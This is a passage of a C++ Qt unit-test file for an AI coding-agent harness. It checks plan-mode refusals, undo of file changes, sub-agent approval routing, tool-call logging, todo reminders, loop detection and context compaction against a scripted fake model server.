  // Typed meanwhile: one message with the picture, not two user messages in a row.
  m_pFake->clearRequests();
  m_pFake->setScript({look("r1"), FakeServer::text("Yes, the legend too.")});
  Agent* agentRef = nullptr;
  auto typed = make(ApprovalDecision::Allow, [&agentRef](AgentOptions& options, Harness& harness) {
    options.onEvent = [&harness, &agentRef](const AgentEvent& event) {
      {
        QMutexLocker lock(&harness.mutex);
        harness.events.append(event);
      }
      if (std::holds_alternative<Event::ToolStart>(event) && agentRef) {
        agentRef->queue("and check the legend");
      }
    };
  });
  agentRef = typed->agent.get();
  typed->agent->send("does the render look right?", makeCancel());
  const QJsonArray merged = messagesOf(m_pFake->requests()[1]);
  QCOMPARE(merged[merged.size() - 2].toObject().value("role").toString(), QString("tool"));
  QCOMPARE(messageText(merged.last().toObject()), QString("and check the legend"));
  QVERIFY(hasImages(merged.last().toObject()));

  // A server that refuses them: once more without, the model told, and later reads say so.
  m_pFake->clearRequests();
  m_pFake->setScript({look("r1"), FakeServer::failure(400, QJsonObject{{"message", "image input is not supported"}}), look("r2"),
                      FakeServer::text("I'll compare them with a command.")});
  auto refused = make();
  refused->agent->send("does the render look right?", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 4);
  const QJsonObject retried = lastMessage(m_pFake->requests()[2]);
  QVERIFY(!hasImages(retried));
  QVERIFY_MATCH(Json::stringify(retried.value("content")), "most likely can't see images");
  QVERIFY(hasNotice(refused->events, "refused the request with the images"));
  const QStringList results = toolResults(m_pFake->requests()[3]);
  QVERIFY_MATCH(results.last(), "this model can't see images");
  QVERIFY(!hasImages(lastMessage(m_pFake->requests()[3])));
  QVERIFY(endsWithDone(refused->events, DoneReason::Stop));
}

void TestAgent::planModeRefusesChangesAndSaysSo() {
  TempDir project(QDir::tempPath(), "smith-plan-");
  write(project.file("a.txt"), "one\n");
  QList<QJsonObject> calls = FakeServer::toolCallDeltas("edit_file", {{"path", "a.txt"}, {"old_string", "one"}, {"new_string", "two"}}, "e1");
  m_pFake->setScript({
      FakeServer::stream(calls, "tool_calls"),
      FakeServer::stream(FakeServer::toolCallDeltas("task", {{"description", "fix"}, {"prompt", "Fix it"}, {"can_write", true}}, "t1"), "tool_calls"),
      FakeServer::stream(FakeServer::toolCallDeltas("read_file", {{"path", "a.txt"}}, "r1"), "tool_calls"),
      FakeServer::text("1. Change one to two in a.txt."),
      FakeServer::text("Done."),
      FakeServer::text("Anything else?"),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.cwd = project.path();
    options.subagentPrompt = "sub";
    options.workerPrompt = "worker";
  });
  h->agent->setPlanning(true);
  QVERIFY(h->agent->planning());
  h->agent->send("make it two", makeCancel());

  // Told up front, in a part of its own that the transcript leaves out.
  const QJsonObject asked = lastMessage(m_pFake->requests()[0]);
  QCOMPARE(messageText(asked), QString("make it two"));
  QVERIFY_MATCH(asked.value("content").toArray().last().toObject().value("text").toString(), "^\\[Plan mode is on");
  // The edit and the working sub-agent are refused without asking; reading still works.
  QCOMPARE(h->approvals, QStringList());
  QCOMPARE(read(project.file("a.txt")), QString("one\n"));
  const QStringList results = toolResults(m_pFake->requests()[3]);
  QCOMPARE(results.size(), 3);
  QVERIFY_MATCH(results[0], "^Error: Plan mode is on");
  QVERIFY_MATCH(results[1], "^Error: Plan mode is on");
  QVERIFY_MATCH(results[2], "one");
  QVERIFY(h->agent->sessionChanges().files.isEmpty());

  // The next message says plan mode is over; the one after says nothing.
  h->agent->setPlanning(false);
  h->agent->send("go ahead", makeCancel());
  QVERIFY_MATCH(lastMessage(m_pFake->requests()[4]).value("content").toArray().last().toObject().value("text").toString(), "^\\[Plan mode is off");
  h->agent->send("thanks", makeCancel());
  QCOMPARE(lastMessage(m_pFake->requests()[5]).value("content").toString(), QString("thanks"));
}

void TestAgent::usageIsReportedPerCall() {
  m_pFake->setScript({FakeServer::stream(FakeServer::toolCallDeltas("glob", {{"pattern", "*.txt"}}), "tool_calls"), FakeServer::text("None.")});
  auto h = make();
  h->agent->send("any text files?", makeCancel());
  QList<Event::Usage> usage;
  for (const AgentEvent& event : h->events) {
    if (const auto* one = std::get_if<Event::Usage>(&event)) {
      usage << *one;
    }
  }
  // One per model call, as the fake server reports them.
  QCOMPARE(usage.size(), 2);
  QCOMPARE(usage[0].promptTokens, qint64(100));
  QCOMPARE(usage[0].completionTokens, qint64(10));
  QVERIFY(usage[1].generationMs >= 0);
}

void TestAgent::sessionChangesCompareWithBefore() {
  TempDir project(QDir::tempPath(), "smith-changes-");
  write(project.file("a.txt"), "one\n");
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("edit_file", {{"path", "a.txt"}, {"old_string", "one"}, {"new_string", "two"}}, "e1"), "tool_calls"),
      FakeServer::text("Changed."),
      FakeServer::stream(FakeServer::toolCallDeltas("edit_file", {{"path", "a.txt"}, {"old_string", "two"}, {"new_string", "three"}}, "e2"), "tool_calls"),
      FakeServer::stream(FakeServer::toolCallDeltas("write_file", {{"path", "b.txt"}, {"content", "new\n"}}, "w1"), "tool_calls"),
      FakeServer::text("Changed again."),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.cwd = project.path(); });
  QVERIFY(h->agent->sessionChanges().files.isEmpty());
  h->agent->send("two", makeCancel());
  h->agent->send("three, and b", makeCancel());

  // Over both turns: each file against how it was before the first change.
  SessionChanges changes = h->agent->sessionChanges();
  QCOMPARE(changes.files.size(), 2);
  QCOMPARE(changes.files[0].file, project.file("a.txt"));
  QVERIFY(changes.files[0].before == std::optional<QByteArray>("one\n"));
  QVERIFY(changes.files[0].now == std::optional<QByteArray>("three\n"));
  QVERIFY(changes.files[1].before == std::optional<QByteArray>());
  QVERIFY(changes.files[1].now == std::optional<QByteArray>("new\n"));
  QVERIFY(changes.untracked.isEmpty());

  // Undone, the second turn's changes are gone; a file back as it was isn't listed.
  h->agent->undo();
  changes = h->agent->sessionChanges();
  QCOMPARE(changes.files.size(), 1);
  QVERIFY(changes.files[0].now == std::optional<QByteArray>("two\n"));
  write(project.file("a.txt"), "one\n");
  QVERIFY(h->agent->sessionChanges().files.isEmpty());

  // Another session starts from nothing.
  write(project.file("a.txt"), "changed by the agent\n");
  h->agent->loadConversation({});
  QVERIFY(h->agent->sessionChanges().files.isEmpty());
}

void TestAgent::deletesAndMovesCanBeUndone() {
  TempDir project(QDir::tempPath(), "smith-delete-move-");
  write(project.file("old.txt"), "old\n");
  write(project.file("name.txt"), "named\n");
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "d1", "delete_file", {{"paths", QJsonArray{"old.txt"}}}),
                          FakeServer::callDelta(1, "m1", "move_file", {{"from", "name.txt"}, {"to", "src/renamed.txt"}})},
                         "tool_calls"),
      FakeServer::text("Tidied."),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.cwd = project.path(); });
  h->agent->send("tidy up", makeCancel());
  QVERIFY(!QFileInfo::exists(project.file("old.txt")));
  QCOMPARE(read(project.file("src/renamed.txt")), QString("named\n"));

  // Seen, unlike a command's changes.
  const SessionChanges changes = h->agent->sessionChanges();
  QVERIFY(changes.untracked.isEmpty());
  QCOMPARE(changes.files.size(), 3);
  const std::optional<UndoResult> undone = h->agent->undo();
  QVERIFY(undone);
  QVERIFY(undone->untracked.isEmpty());
  QCOMPARE(undone->skipped, QStringList());
  QCOMPARE(read(project.file("old.txt")), QString("old\n"));
  QCOMPARE(read(project.file("name.txt")), QString("named\n"));
  QVERIFY(!QFileInfo::exists(project.file("src/renamed.txt")));

  // Plan mode refuses them, as it does other changes.
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("delete_file", {{"paths", QJsonArray{"old.txt"}}}, "d2"), "tool_calls"),
      FakeServer::text("Planned."),
  });
  h->agent->setPlanning(true);
  h->agent->send("delete it", makeCancel());
  QVERIFY(QFileInfo::exists(project.file("old.txt")));
}

void TestAgent::subagentCanBeSentToWork() {
  TempDir project(QDir::tempPath(), "smith-worker-");
  write(project.file("a.txt"), "one\n");
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("task", {{"description", "fix a"}, {"prompt", "Change one to two in a.txt"}, {"can_write", true}}),
                         "tool_calls"),
      // The sub-agent edits, then reports.
      FakeServer::stream(FakeServer::toolCallDeltas("edit_file", {{"path", "a.txt"}, {"old_string", "one"}, {"new_string", "two"}}, "e1"), "tool_calls"),
      FakeServer::text("Changed a.txt."),
      FakeServer::text("Done."),
  });
  QStringList asked;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.cwd = project.path();
    options.subagentPrompt = "SUB";
    options.workerPrompt = "WORKER";
    options.approve = [&](const ApprovalRequest& request) {
      asked << request.tool + "|" + request.note;
      return ApprovalDecision::Allow;
    };
  });
  h->agent->send("fix it", makeCancel());

  QVERIFY(toolNames(m_pFake->requests()[0]).contains("task"));
  const QJsonObject child = m_pFake->requests()[1];
  QCOMPARE(messagesOf(child)[0].toObject().value("content").toString(), QString("WORKER"));
  QVERIFY2(toolNames(child).contains("edit_file") && toolNames(child).contains("bash"), "a worker gets the tools that change things");
  QVERIFY2(!toolNames(child).contains("task") && !toolNames(child).contains("todo_write"), "but no sub-agents or checklist of its own");
  // Its change is asked about through the main agent, and shown like the agent's own.
  QCOMPARE(asked, QStringList({"edit_file|Sub-agent \"fix a\":"}));
  QCOMPARE(read(project.file("a.txt")), QString("two\n"));
  bool shown = false;
  for (const AgentEvent& event : h->events) {
    const auto* end = std::get_if<Event::ToolEnd>(&event);
    shown = shown || (end && end->name == "edit_file" && end->summary == QString::fromUtf8("fix a \u203a a.txt") && end->diff);
  }
  QVERIFY(shown);

  // The turn's undo takes the sub-agent's change back with it.
  const std::optional<UndoResult> undone = h->agent->undo();
  QVERIFY(undone);
  QCOMPARE(undone->restored, QStringList({project.file("a.txt")}));
  QCOMPARE(read(project.file("a.txt")), QString("one\n"));
}

void TestAgent::subagentAsksThroughMainAgent() {
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("task", {{"description", "check hosts"}, {"prompt", "Read /etc/hostname"}}), "tool_calls"),
      FakeServer::stream({FakeServer::callDelta(0, "s1", "read_file", {{"path", "/etc/hostname"}})}, "tool_calls"),
      FakeServer::text("hostname read"),
      FakeServer::text("done"),
  });
  QStringList notes;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.subagentPrompt = "SUB";
    options.approve = [&](const ApprovalRequest& request) {
      notes << request.note;
      return ApprovalDecision::Deny;
    };
  });
  h->agent->send("go", makeCancel());
  QCOMPARE(notes, QStringList({"Sub-agent \"check hosts\": Reads outside the project folder."}));
  QVERIFY_MATCH(lastMessage(m_pFake->requests()[2]).value("content").toString(), "^Error: The user declined");
}

void TestAgent::loadingConversationIsntRecorded() {
  auto h = make();
  h->agent->loadConversation({userMessage("earlier"), assistant("reply")});
  const Messages messages = h->agent->messages();
  QCOMPARE(messages.size(), 3);
  QCOMPARE(messageText(messages[1]), QString("earlier"));
  QCOMPARE(messageText(messages[2]), QString("reply"));
  QVERIFY(h->changes.isEmpty());
  QVERIFY(!h->agent->canUndo());
}

void TestAgent::resumedHistoryIsRepaired() {
  const Messages history = {userMessage("do it"), assistantCall("t1", "bash", {{"command", "ls"}})};
  m_pFake->setScript({FakeServer::text("Continuing.")});
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.history = history; });
  h->agent->send("go on", makeCancel());
  const QJsonObject repaired = messagesOf(m_pFake->requests()[0])[3].toObject();
  QCOMPARE(repaired.value("role").toString(), QString("tool"));
  QCOMPARE(repaired.value("tool_call_id").toString(), QString("t1"));
}

void TestAgent::brokenToolArgumentsStayOutOfTheHistory() {
  // The model's call cut off mid-JSON: the tool says so, and the history sends "{}" in its place.
  const QJsonObject broken{{"tool_calls", QJsonArray{QJsonObject{{"index", 0},
                                                                 {"id", "b1"},
                                                                 {"type", "function"},
                                                                 {"function", QJsonObject{{"name", "read_file"}, {"arguments", "{\"path\": \"READ"}}}}}}};
  m_pFake->setScript({FakeServer::stream({broken}, "tool_calls"), FakeServer::text("Sorry."), FakeServer::text("Still fine.")});
  auto h = make(ApprovalDecision::Allow);
  h->agent->send("read it", makeCancel());
  const QJsonArray sent = messagesOf(m_pFake->requests()[1]);
  const QJsonObject call = sent[2].toObject().value("tool_calls").toArray()[0].toObject();
  QCOMPARE(call.value("function").toObject().value("arguments").toString(), QString("{}"));
  QVERIFY_MATCH(sent[3].toObject().value("content").toString(), "not valid JSON: \\{\"path\": \"READ");

  // A session saved before this was fixed gets the same repair when it's resumed.
  Messages saved = {userMessage("read it"), assistantCall("b2", "read_file", {})};
  QJsonArray calls = saved[1].value("tool_calls").toArray();
  QJsonObject first = calls[0].toObject();
  first["function"] = QJsonObject{{"name", "read_file"}, {"arguments", "{\"path\": "}};
  calls[0] = first;
  saved[1]["tool_calls"] = calls;
  saved.append(toolMessage("b2", "Error: The arguments were not valid JSON"));
  auto resumed = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.history = saved; });
  resumed->agent->send("go on", makeCancel());
  const QJsonObject repaired = messagesOf(m_pFake->requests()[2])[2].toObject().value("tool_calls").toArray()[0].toObject();
  QCOMPARE(repaired.value("function").toObject().value("arguments").toString(), QString("{}"));
}

void TestAgent::everyToolCallIsLogged() {
  QMutex mutex;
  QList<ToolRun> runs;
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "t0", "bash", {{"command", "echo logged"}}), FakeServer::callDelta(1, "t1", "no_such_tool", {}),
                          FakeServer::callDelta(2, "t2", "glob", {{"pattern", "*.nothing"}})},
                         "tool_calls"),
      FakeServer::stream(FakeServer::toolCallDeltas("bash", {{"command", "echo refused"}}), "tool_calls"),
      FakeServer::stream(FakeServer::toolCallDeltas("task", {{"description", "look"}, {"prompt", "look around"}}), "tool_calls"),
      // The sub-agent's call, then its report, then the parent's answer.
      FakeServer::stream(FakeServer::toolCallDeltas("glob", {{"pattern", "*.md"}}, "s1"), "tool_calls"),
      FakeServer::text("nothing here"),
      FakeServer::text("done"),
  });
  QList<ApprovalDecision> decisions{ApprovalDecision::Allow, ApprovalDecision::Deny};
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.approve = [&](const ApprovalRequest&) { return decisions.takeFirst(); };
    options.onToolRun = [&](const ToolRun& run) {
      QMutexLocker lock(&mutex);
      runs.append(run);
    };
    options.subagentPrompt = "SUB";
  });
  h->agent->send("go", makeCancel());

  QStringList shown;
  for (const ToolRun& run : runs) {
    shown << QStringList{run.tool, run.status, run.approval, run.subagent}.join('|');
  }
  QCOMPARE(shown, QStringList({
                      "bash|ok|allowed|",
                      "no_such_tool|invalid||",
                      "glob|ok|not needed|",
                      "bash|denied|denied|",
                      "glob|ok|not needed|look",
                      "task|ok|not needed|",
                  }));
  QCOMPARE(runs[0].input.toObject(), QJsonObject({{"command", "echo logged"}}));
  QCOMPARE(runs[0].output, QString("logged"));
  QCOMPARE(runs[5].output, QString("nothing here"));
  for (const ToolRun& run : runs) {
    QVERIFY(QDateTime::fromString(run.time, Qt::ISODateWithMs).isValid() && run.durationMs >= 0);
  }
}

void TestAgent::todoWriteAndReminder() {
  auto todoCall = [](const QList<QPair<QString, QString>>& todos, const QString& id = "todo1") {
    return FakeServer::stream(FakeServer::toolCallDeltas("todo_write", {{"todos", todoArray(todos)}}, id), "tool_calls");
  };
  m_pFake->setScript({
      todoCall({{"Read the code", "in_progress"}, {"Fix the bug", "pending"}}),
      // Stops with steps left: reminded.
      FakeServer::text("I looked at it."),
      todoCall({{"Read the code", "completed"}, {"Fix the bug", "in_progress"}}, "todo2"),
      // Stops again: not reminded twice in one turn.
      FakeServer::text("Still on it."),
  });
  auto h = make();
  h->agent->send("fix it", makeCancel());

  QCOMPARE(m_pFake->requests().size(), 4);
  const QJsonObject reminder = lastMessage(m_pFake->requests()[2]);
  QCOMPARE(reminder.value("role").toString(), QString("user"));
  QVERIFY_MATCH(reminder.value("content").toString(), "^\\[Reminder\\] Your todo list still has unfinished steps:\\n\\[>\\] Read the code\\n\\[ \\] Fix the bug");
  QVERIFY_MATCH(lastMessage(m_pFake->requests()[1]).value("content").toString(), "Todo list updated \\(0/2 done\\)");
  const TodoList todos = h->agent->todos();
  QCOMPARE(todos.size(), 2);
  QCOMPARE(todos[0].status, TodoStatus::Completed);
  QCOMPARE(todos[1].status, TodoStatus::InProgress);
  int todoEvents = 0;
  for (const AgentEvent& event : h->events) {
    todoEvents += std::holds_alternative<Event::Todos>(event) ? 1 : 0;
  }
  QCOMPARE(todoEvents, 2);
  QVERIFY(hasNotice(h->events, "Reminded the agent of 2 unfinished todos"));
}

void TestAgent::noReminderForTheUsersStepsOrAnOldList() {
  // The rest is the user's to do: the agent stops there.
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("todo_write", {{"todos", todoArray({{"Fix the build", "completed"}, {"Try it by hand", "waiting"}})}}),
                         "tool_calls"),
      FakeServer::text("Built. Could you try it?"),
  });
  auto h = make();
  h->agent->send("fix the build", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY_MATCH(lastMessage(m_pFake->requests()[1]).value("content").toString(),
                "\\[\\?\\] Try it by hand \\(waiting on the user\\)\\n\\nThe rest is waiting on the user");
  QVERIFY(!hasNotice(h->events, "Reminded"));
  QCOMPARE(h->agent->todos().value(1).status, TodoStatus::Waiting);

  // A list left from an earlier task isn't what this turn is about.
  m_pFake->clearRequests();
  auto old = make(ApprovalDecision::Allow, [](AgentOptions& options, Harness&) {
    options.history = {
        userMessage("plan it"),
        assistantCall("t1", "todo_write", {{"todos", todoArray({{"Write tests", "completed"}, {"Ship it", "pending"}})}}),
        toolMessage("t1", "Todo list updated"),
        assistant("Planned."),
    };
  });
  m_pFake->setScript({FakeServer::text("It parses the flags.")});
  old->agent->send("what does main.cpp do?", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 1);
  QVERIFY(!hasNotice(old->events, "Reminded"));
}

void TestAgent::todoReminderCanBeTurnedOff() {
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("todo_write", {{"todos", todoArray({{"Step one", "completed"}, {"Step two", "pending"}})}}),
                         "tool_calls"),
      FakeServer::text("Step one is done."),
  });
  auto h = make(ApprovalDecision::Allow, [](AgentOptions& options, Harness&) {
    options.settingsFor = [](const QString&, const QString&) {
      ModelSettings settings;
      settings.todoReminder = false;
      return settings;
    };
  });
  h->agent->send("do step one, then stop", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY(!hasNotice(h->events, "Reminded"));
}

void TestAgent::configParamsGoWithRequests() {
  QStringList asked;
  m_pFake->setScript({FakeServer::text("Hi.")});
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.reasoning = "off";
    options.temperature = 0.3;
    options.settingsFor = [&](const QString& endpoint, const QString& model) {
      asked << endpoint + "/" + model;
      ModelSettings settings;
      settings.params = QJsonObject{{"top_k", 20}, {"temperature", 0.9}, {"chat_template_kwargs", QJsonObject{{"preserve", true}}}};
      return settings;
    };
  });
  h->agent->send("hi", makeCancel());
  const QJsonObject request = m_pFake->requests().value(0);
  QCOMPARE(request.value("top_k").toInt(), 20);
  // What you chose for this run wins: --temperature, and /reasoning beside the config's template arguments.
  QCOMPARE(request.value("temperature").toDouble(), 0.3);
  QCOMPARE(request.value("chat_template_kwargs").toObject(), QJsonObject({{"preserve", true}, {"enable_thinking", false}}));
  QCOMPARE(request.value("model").toString(), QString("fake"));
  // A server given by URL has no endpoint name.
  QVERIFY(asked.contains("/fake"));
}

void TestAgent::loopingResponsesAreStopped() {
  const QString passage = "Wait, the build needs the flag. Let me check the CMake file again to see whether the flag is set, because if it "
                          "isn't then the build will fail the same way it did before, and I should look at that first. ";
  QList<QJsonObject> looping;
  for (int i = 0; i < 12; i++) {
    looping << QJsonObject{{"reasoning_content", passage}};
  }
  looping << QJsonObject{{"content", "never reached"}};
  const FakeServer::Reply loop = FakeServer::stream(looping, "stop");
  auto watching = [](AgentOptions& options, Harness&) {
    options.settingsFor = [](const QString&, const QString&) {
      ModelSettings settings;
      settings.loopDetection = true;
      return settings;
    };
  };

  // Stopped, and asked once more with a note that goes with that request only.
  m_pFake->setScript({loop, FakeServer::text("Done.")});
  auto h = make(ApprovalDecision::Allow, watching);
  h->agent->send("build it", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY_MATCH(Json::stringify(lastMessage(m_pFake->requests()[1]).value("content")), "Smith stopped your last response");
  QVERIFY(hasNotice(h->events, "repeating itself"));
  QVERIFY(!textOf(h->events, BlockKind::Text).contains("never reached"));
  QVERIFY(textOf(h->events, BlockKind::Reasoning).size() < passage.size() * 8);
  const Messages history = h->agent->messages();
  QCOMPARE(history.size(), 3);
  QCOMPARE(messageText(history[1]), QString("build it"));
  QCOMPARE(messageText(history[2]), QString("Done."));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));

  // Twice in a row: the turn ends.
  m_pFake->clearRequests();
  m_pFake->setScript({loop, loop, FakeServer::text("unused")});
  auto again = make(ApprovalDecision::Allow, watching);
  again->agent->send("build it", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY(hasNotice(again->events, "round in circles again"));
  QCOMPARE(again->agent->messages().size(), 2);
  QVERIFY(endsWithDone(again->events, DoneReason::Stop));

  // Off: the response is left alone.
  m_pFake->clearRequests();
  m_pFake->setScript({loop});
  auto off = make();
  off->agent->send("build it", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 1);
  QCOMPARE(messageText(off->agent->messages().last()), QString("never reached"));
}

void TestAgent::repeatedToolCallsAreStopped() {
  write(m_pDir->file("notes.txt"), "a\n");
  auto read = [](const QString& id) { return FakeServer::stream({FakeServer::callDelta(0, id, "read_file", {{"path", "notes.txt"}})}, "tool_calls"); };
  auto watching = [](AgentOptions& options, Harness&) {
    options.settingsFor = [](const QString&, const QString&) {
      ModelSettings settings;
      settings.loopDetection = true;
      return settings;
    };
  };

  // The third time the same call comes back the same, the model is told; it can still go on.
  m_pFake->setScript({read("r1"), read("r2"), read("r3"), FakeServer::text("Done.")});
  auto h = make(ApprovalDecision::Allow, watching);
  h->agent->send("check the notes", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 4);
  QStringList results = toolResults(m_pFake->requests()[3]);
  QCOMPARE(results.size(), 3);
  QVERIFY_NO_MATCH(results[1], "Smith:");
  QVERIFY_MATCH(results[2], "^1\\ta\\n\\n\\[Smith: this exact call has now given this exact result 3 times");
  QVERIFY(hasNotice(h->events, "told it to try something else"));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
  QCOMPARE(messageText(h->agent->messages().last()), QString("Done."));

  // Once more after that, and the turn ends.
  m_pFake->clearRequests();
  m_pFake->setScript({read("r1"), read("r2"), read("r3"), read("r4"), FakeServer::text("unused")});
  auto stuck = make(ApprovalDecision::Allow, watching);
  stuck->agent->send("check the notes", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 4);
  QVERIFY(hasNotice(stuck->events, "kept making the same calls"));
  QVERIFY(endsWithDone(stuck->events, DoneReason::Stop));
  QCOMPARE(stuck->agent->messages().last().value("role").toString(), QString("tool"));

  // The same call with a different result each time (the file changed in between) isn't a repeat.
  m_pFake->clearRequests();
  auto edit = [](const QString& id, const QString& from, const QString& to) {
    return FakeServer::stream({FakeServer::callDelta(0, id, "edit_file", {{"path", "notes.txt"}, {"old_string", from}, {"new_string", to}})},
                              "tool_calls");
  };
  m_pFake->setScript({read("r1"), edit("e1", "a", "b"), read("r2"), edit("e2", "b", "c"), read("r3"), FakeServer::text("Done.")});
  auto changing = make(ApprovalDecision::Allow, watching);
  changing->agent->send("check the notes", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 6);
  for (const QString& result : toolResults(m_pFake->requests()[5])) {
    QVERIFY_NO_MATCH(result, "Smith:");
  }
  QVERIFY(!hasNotice(changing->events, "try something else"));

  // Off: nothing is said.
  write(m_pDir->file("notes.txt"), "a\n");
  m_pFake->clearRequests();
  m_pFake->setScript({read("r1"), read("r2"), read("r3"), read("r4"), FakeServer::text("Done.")});
  auto off = make();
  off->agent->send("check the notes", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 5);
  for (const QString& result : toolResults(m_pFake->requests()[4])) {
    QVERIFY_NO_MATCH(result, "Smith:");
  }
}

void TestAgent::repeatsStillCountAfterCompacting() {
  write(m_pDir->file("notes.txt"), "a\n");
  auto read = [](const QString& id) { return FakeServer::stream({FakeServer::callDelta(0, id, "read_file", {{"path", "notes.txt"}})}, "tool_calls"); };
  const QString filler(4000, 'w');
  m_pFake->setScript({
      read("r1"),
      read("r2"),
      FakeServer::failure(400, QJsonObject{{"code", 400},
                                           {"message", "the request exceeds the available context size, try increasing it"},
                                           {"type", "exceed_context_size_error"},
                                           {"n_prompt_tokens", 9000},
                                           {"n_ctx", 8192}}),
      FakeServer::plain("Summary of the earlier tasks."),
      read("r3"),
      read("r4"),
      FakeServer::text("Done."),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.history = {userMessage("first task " + filler), assistant("did the first task " + filler), userMessage("second task " + filler),
                       assistant("did the second task " + filler)};
    options.settingsFor = [](const QString&, const QString&) {
      ModelSettings settings;
      settings.loopDetection = true;
      return settings;
    };
  });
  h->agent->send("check the notes", makeCancel());

  QCOMPARE(m_pFake->requests().size(), 7);
  QVERIFY(hasNotice(h->events, "Summarized"));
  // Two reads before compacting, two after: one of them is forgiven, so the fourth is the third that counts.
  const QStringList results = toolResults(m_pFake->requests()[6]);
  QVERIFY_NO_MATCH(results[results.size() - 2], "Smith:");
  QVERIFY_MATCH(results.last(), "\\[Smith: this exact call has now given this exact result 3 times");
}

void TestAgent::longSummariesAreShortened() {
  Messages history;
  for (int i = 0; i < 6; i++) {
    history << userMessage(QString("question %1 ").arg(i) + QString(1500, 'x'));
    history << assistant(QString("answer %1 ").arg(i) + QString(1500, 'y'));
  }
  m_pFake->setScript({FakeServer::plain("## Done (don't redo)\n" + QString(6000, 'z')), FakeServer::plain("## Done (don't redo)\nShort."),
                      FakeServer::text("Done.")});
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.history = history;
    options.contextSize = 4000;
  });
  h->agent->send("latest question", makeCancel());

  QCOMPARE(m_pFake->requests().size(), 3);
  // 4000 tokens, compacting at 75%: a sixth of that is 500 tokens, about 375 words.
  QVERIFY_MATCH(messagesOf(m_pFake->requests()[0])[0].toObject().value("content").toString(), "Keep the whole summary under 375 words\\.$");
  QVERIFY_MATCH(messagesOf(m_pFake->requests()[1])[1].toObject().value("content").toString(), "^This summary is too long: shorten it to under 375 words");
  const QString start = messagesOf(m_pFake->requests()[2])[1].toObject().value("content").toString();
  QVERIFY(start.startsWith(SUMMARY_PREFIX + "## Done (don't redo)\nShort."));
}

void TestAgent::compactAtComesFromTheConfig() {
  // Under Smith's threshold, with room for the system prompt to grow.
  Messages history;
  for (int i = 0; i < 6; i++) {
    history << userMessage(QString("question %1 ").arg(i) + QString(1500, 'x'));
    history << assistant(QString("answer %1 ").arg(i) + QString(1500, 'y'));
  }
  auto withCompactAt = [&](std::optional<double> compactAt) {
    return [&history, compactAt](AgentOptions& options, Harness&) {
      options.history = history;
      options.contextSize = 12000;
      options.settingsFor = [compactAt](const QString&, const QString&) {
        ModelSettings settings;
        settings.compactAt = compactAt;
        return settings;
      };
    };
  };

  // Smith's own threshold: not yet.
  m_pFake->setScript({FakeServer::text("Done.")});
  auto standard = make(ApprovalDecision::Allow, withCompactAt(std::nullopt));
  standard->agent->send("latest question", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 1);
  QVERIFY(!hasNotice(standard->events, "Summarized"));

  // A lower one: summarized first, and left below it, so it doesn't come back at the next step.
  m_pFake->clearRequests();
  m_pFake->setScript({FakeServer::plain("Summary: six questions."), FakeServer::text("Done.")});
  auto early = make(ApprovalDecision::Allow, withCompactAt(0.3));
  early->agent->send("latest question", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY(!m_pFake->requests()[0].contains("stream"));
  QVERIFY(hasNotice(early->events, "Summarized"));
  QVERIFY(estimateTokens(early->agent->messages()) < 3000);
}

void TestAgent::checklistSurvivesResumeAndCompaction() {
  const QJsonArray todos = todoArray({{"Write tests", "completed"}, {"Ship it", "pending"}});
  Messages history = {
      userMessage("plan it"),
      assistantCall("t1", "todo_write", {{"todos", todos}}),
      toolMessage("t1", "Todo list updated"),
      assistant("Planned."),
  };
  // Long enough that the start gets summarized.
  for (int i = 0; i < 4; i++) {
    history << userMessage(QString(1500, 'x')) << assistant(QString(1500, 'y'));
  }
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.history = history;
    options.contextSize = 4000;
  });
  const TodoList loaded = h->agent->todos();
  QCOMPARE(loaded, TodoList({Todo{"Write tests", TodoStatus::Completed}, Todo{"Ship it", TodoStatus::Pending}}));

  m_pFake->setScript({FakeServer::plain("We planned the work.")});
  h->agent->compactNow(makeCancel());
  QVERIFY_MATCH(messageText(h->agent->messages()[1]), "Your todo list so far:\\n\\[x\\] Write tests\\n\\[ \\] Ship it");
}

void TestAgent::askUserOnlyWithAWayToAsk() {
  m_pFake->setScript({FakeServer::text("hi")});
  make()->agent->send("hi", makeCancel());
  QVERIFY(toolNames(m_pFake->requests()[0]).contains("todo_write"));
  QVERIFY(!toolNames(m_pFake->requests()[0]).contains("ask_user"));

  m_pFake->setScript({FakeServer::text("hi")});
